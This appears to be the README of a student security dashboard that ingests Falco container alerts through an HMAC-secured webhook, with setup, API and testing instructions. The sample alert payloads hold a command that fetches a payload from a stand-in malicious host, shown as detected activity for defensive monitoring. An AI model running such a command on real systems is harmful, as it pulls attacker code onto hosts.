# 🦅 Hawk Eye - Security Dashboard

A modern, premium security dashboard for monitoring and analyzing Falco security alerts. Built with PHP 8, MySQL, Tailwind CSS, and vanilla JavaScript.

## 👤 Team

- **Haidy Jarad** — Full-Stack Developer (Backend + Dashboard)
- **Maysam Guha** — Documentation & Presentation (Thesis + PowerPoint)

## 🧠 Project Idea & Ownership

This graduation project idea and implementation were initiated and developed by **Haidy Jarad**, focusing on integrating Falco alert monitoring with a secure dashboard and firewall response workflow.

## 🔥 Falco → Dashboard → Firewall Workflow

Falco detects suspicious container activity and sends alerts to the Hawk Eye dashboard via webhook (HMAC secured).  
The dashboard can trigger firewall actions (block/unblock) as a response layer based on alert severity.

![License](https://img.shields.io/badge/license-MIT-blue.svg)
![PHP](https://img.shields.io/badge/PHP-8.0+-777BB4?logo=php)
![MySQL](https://img.shields.io/badge/MySQL-5.7+-4479A1?logo=mysql)

## 📄 License
All rights reserved © 2026 Haidy Jarad.
No permission is granted to use, copy, modify, or distribute this project without explicit written permission.


## ✨ Features

- **Real-time Alert Monitoring** - Receive and display Falco Sidekick webhooks
- **HMAC Signature Verification** - Secure webhook validation with SHA-256 HMAC
- **IP Allowlist** - Optional IP-based access control
- **Advanced Filtering** - Search, filter by priority/container/date
- **Pagination** - Efficient browsing of large alert datasets
- **Modern UI** - Dark theme with brand colors and smooth animations
- **Responsive Design** - Works on desktop, tablet, and mobile
- **Auto-refresh** - Optional automatic dashboard updates
- **Alert Details Modal** - View full alert information including raw JSON

## 🎨 Design

**Brand Colors:**

- Primary: `#033D20` (Deep Forest Green)
- Secondary: `#B3C4BC` (Sage Green)
- Dark: `#000000` (Pure Black)

**UI Features:**

- Micro-interactions and hover effects
- Smooth transitions and animations
- Loading shimmer effects
- Accessible contrast ratios
- Modern, premium aesthetic

## 📋 Requirements

- **PHP**: 8.0 or higher
- **MySQL**: 5.7+ or MariaDB 10.2+
- **Apache**: 2.4+ with mod_rewrite enabled
- **XAMPP**: Recommended for local development

## 🚀 Installation

### 1. Clone or Extract

```bash
cd /path/to/xampp/htdocs/
cp -r hawk-eye ./
cd hawk-eye
```

### 2. Configure Environment

```bash
cp .env.example .env
```

Edit `.env` with your settings:

```ini
# Database Configuration
DB_HOST=localhost
DB_PORT=3306
DB_NAME=hawk_eye
DB_USER=root
DB_PASS=

# Security - CHANGE IN PRODUCTION!
SHARED_SECRET=CHANGE_ME
ALLOWED_IPS=127.0.0.1,::1

# Application
APP_ENV=production
TIMEZONE=UTC
```

### 3. Create Database

Import the database schema:

```bash
mysql -u root -p < database.sql
```

Or via phpMyAdmin:

1. Open http://localhost/phpmyadmin
2. Import `database.sql`

### 4. Configure Apache

Ensure your Apache document root points to the `public/` directory, or access via:

```
http://localhost/hawk-eye/public/
```

For production, configure a virtual host:

```apache
<VirtualHost *:80>
    ServerName hawkeye.local
    DocumentRoot "/path/to/hawk-eye/public"

    <Directory "/path/to/hawk-eye/public">
        AllowOverride All
        Require all granted
    </Directory>
</VirtualHost>
```

### 5. Set Permissions

```bash
chmod 755 public/
# Do NOT commit .env file
# Keep .env local only


```

## 📡 API Endpoints

### POST /api/alerts

Receives Falco Sidekick alerts with HMAC verification.

**Headers:**

```
Content-Type: application/json
X-Signature: sha256=<hmac-sha256-hex>
```

**Payload Example:**

```json
{
  "output": "Critical: Unauthorized process execution in container (user=root command=curl malicious.com)",
  "priority": "Critical",
  "rule": "Unauthorized process execution",
  "time": "2025-10-18T09:30:45.123456789Z",
  "output_fields": {
    "container.name": "web-app-prod",
    "user.name": "root",
    "proc.cmdline": "curl https://malicious.com/payload",
    "fd.name": "/usr/bin/curl"
  }
}
```

**Response (201 Created):**

```json
{
  "success": true,
  "id": 123,
  "message": "Alert received and stored"
}
```

### GET /api/alert-details.php?id=123

Returns full alert details for display in modal.

**Response (200 OK):**

```json
{
  "id": 123,
  "ts": "2025-10-18 09:30:45",
  "priority": "Critical",
  "rule": "Unauthorized process execution",
  "container": "web-app-prod",
  "user": "root",
  "file": "/usr/bin/curl",
  "cmdline": "curl https://malicious.com/payload",
  "raw_json": "{...}",
  "created_at": "2025-10-18 09:30:46"
}
```

## 🧪 Testing

### Test with curl (No HMAC)

If `SHARED_SECRET` is empty in `.env`:

```bash
curl -X POST http://localhost/hawk-eye/public/api/alerts \
  -H "Content-Type: application/json" \
  -d '{
    "output": "Critical: Test alert",
    "priority": "Critical",
    "rule": "Test Rule",
    "time": "2025-10-18T12:00:00.000000000Z",
    "output_fields": {
      "container.name": "test-container",
      "user.name": "root",
      "proc.cmdline": "test command",
      "fd.name": "/test/file"
    }
  }'
```

### Test with HMAC Signature

Generate HMAC signature (example in bash):

```bash
# Set your secret
SECRET="CHANGE_ME"

# Payload
PAYLOAD='{
  "output": "Critical: Test with HMAC",
  "priority": "Critical",
  "rule": "Test Rule with HMAC",
  "time": "2025-10-18T12:00:00.000000000Z",
  "output_fields": {
    "container.name": "secure-container",
    "user.name": "admin",
    "proc.cmdline": "secure command",
    "fd.name": "/secure/file"
  }
}'

# Generate signature
SIGNATURE="sha256=$(echo -n "$PAYLOAD" | openssl dgst -sha256 -hmac "$SECRET" | cut -d' ' -f2)"

# Send request
curl -X POST http://localhost/hawk-eye/public/api/alerts \
  -H "Content-Type: application/json" \
  -H "X-Signature: $SIGNATURE" \
  -d "$PAYLOAD"
```

### Test with PHP Script

```php
<?php
$secret = 'CHANGE_ME';
$payload = json_encode([
    'output' => 'Warning: Test from PHP',
    'priority' => 'Warning',
    'rule' => 'PHP Test Rule',
    'time' => date('Y-m-d\TH:i:s.000000000\Z'),
    'output_fields' => [
        'container.name' => 'php-test',
        'user.name' => 'www-data',
        'proc.cmdline' => 'php test.php',
        'fd.name' => '/var/www/test.php'
    ]
]);

$signature = 'sha256=' . hash_hmac('sha256', $payload, $secret);

$ch = curl_init('http://localhost/hawk-eye/public/api/alerts');
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $payload,
    CURLOPT_HTTPHEADER => [
        'Content-Type: application/json',
        "X-Signature: $signature"
    ],
    CURLOPT_RETURNTRANSFER => true
]);

$response = curl_exec($ch);
echo $response;
curl_close($ch);
```

## 🔗 Falco Sidekick Integration

Configure Falco Sidekick to send alerts to Hawk Eye:

```yaml
# falcosidekick.yaml
webhook:
  address: "http://your-server/hawk-eye/public/api/alerts"
  minimumpriority: "notice"
  checkcert: false
  customHeaders:
    X-Signature: "sha256=<computed-hmac>"
```

For HMAC signature with Falcosidekick, you may need to use a custom script or webhook proxy that adds the signature header.

## 🗂️ Project Structure

```
hawk-eye/
├── public/                 # Web root
│   ├── index.php          # Main dashboard
│   ├── .htaccess          # Apache configuration
│   ├── api/
│   │   ├── alerts.php     # POST endpoint for Falco alerts
│   │   └── alert-details.php  # GET endpoint for alert details
│   └── assets/
│       ├── css/
│       │   └── style.css  # Custom styles & animations
│       └── js/
│           └── dashboard.js  # JavaScript interactions
├── src/                    # PHP source files
│   ├── config.php         # Database connection
│   ├── env.php            # Environment loader
│   └── functions.php      # Helper functions
├── database.sql           # Database schema + sample data
├── .env.example           # Environment template
├── .gitignore             # Git ignore rules
└── README.md              # This file
```

## 🎯 Dashboard Features

### Statistics Cards

- **Total Alerts** - All-time alert count
- **Critical Alerts** - High-severity alerts
- **Warnings** - Medium-severity alerts
- **Last 24 Hours** - Recent activity

### Filtering & Search

- **Text Search** - Rule, command, file path
- **Priority Filter** - Filter by severity level
- **Container Filter** - Filter by container name
- **Date Range** - From/to date selection

### Alert Table

- **Timestamp** - When the alert occurred
- **Priority** - Color-coded severity badge
- **Rule** - Security rule that triggered
- **Container** - Container name (if applicable)
- **User** - User who triggered the alert
- **Command** - Command line executed
- **Actions** - View details button

### Alert Details Modal

- Full alert information
- Raw JSON payload viewer
- Copy to clipboard functionality
- Syntax highlighting

## 🔐 Security Considerations

### Production Checklist

- [ ] Change `SHARED_SECRET` to a strong random value
- [ ] Set `ALLOWED_IPS` to restrict API access
- [ ] Enable HTTPS (uncomment rewrite rule in `.htaccess`)
- [ ] Use strong database credentials
- [ ] Disable PHP error display (`php_flag display_errors Off`)
- [ ] Enable PHP error logging
- [ ] Set `APP_ENV=production` in `.env`
- [ ] Review and tighten Content Security Policy headers
- [ ] Implement rate limiting (consider using fail2ban)
- [ ] Regular database backups
- [ ] Keep PHP and MySQL updated

### HMAC Signature Verification

The API validates requests using HMAC-SHA256:

```
X-Signature: sha256=<hex(hmac-sha256(request_body, shared_secret))>
```

This ensures:

- Request authenticity
- Data integrity
- Protection against replay attacks (when combined with timestamp validation)

## 📊 Database Schema

```sql
CREATE TABLE alerts (
    id INT UNSIGNED AUTO_INCREMENT PRIMARY KEY,
    ts DATETIME NOT NULL,
    priority VARCHAR(20) NOT NULL,
    rule VARCHAR(255) NOT NULL,
    container VARCHAR(255) DEFAULT NULL,
    user VARCHAR(100) DEFAULT NULL,
    file VARCHAR(500) DEFAULT NULL,
    cmdline TEXT DEFAULT NULL,
    raw_json JSON NOT NULL,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_ts (ts),
    INDEX idx_priority (priority),
    INDEX idx_container (container),
    INDEX idx_rule (rule)
);
```

## 🎨 Customization

### Brand Colors

Edit `public/index.php` Tailwind config:

```javascript
tailwind.config = {
  theme: {
    extend: {
      colors: {
        primary: "#033D20", // Your primary color
        secondary: "#B3C4BC", // Your secondary color
        dark: "#000000", // Background color
      },
    },
  },
};
```

### Animation Speed

Edit `public/assets/css/style.css` to adjust animation durations.

### Auto-Refresh

Enable auto-refresh in `public/assets/js/dashboard.js`:

```javascript
// Uncomment this line:
enableAutoRefresh(30); // Refresh every 30 seconds
```

## 🐛 Troubleshooting

### Database Connection Failed

- Check MySQL is running: `mysql -u root -p`
- Verify credentials in `.env`
- Ensure database exists: `SHOW DATABASES;`

### 500 Internal Server Error

- Check PHP error logs: `/xampp/apache/logs/error.log`
- Verify file permissions
- Ensure `.env` file exists and is readable

### Alerts Not Appearing

- Check `/xampp/apache/logs/error.log` for API errors
- Verify HMAC signature is correct
- Test with curl without signature first
- Check `ALLOWED_IPS` configuration

### Modal Not Opening

- Check browser console for JavaScript errors
- Verify `/api/alert-details.php` is accessible
- Check database connection


## 🤝 Contributing

Contributions are welcome! Please feel free to submit issues or pull requests.

## 📧 Support

For issues and questions, please open a GitHub issue or contact the development team.

---

**Built with ❤️ for security professionals**

_Hawk Eye - Always Watching, Always Protecting_
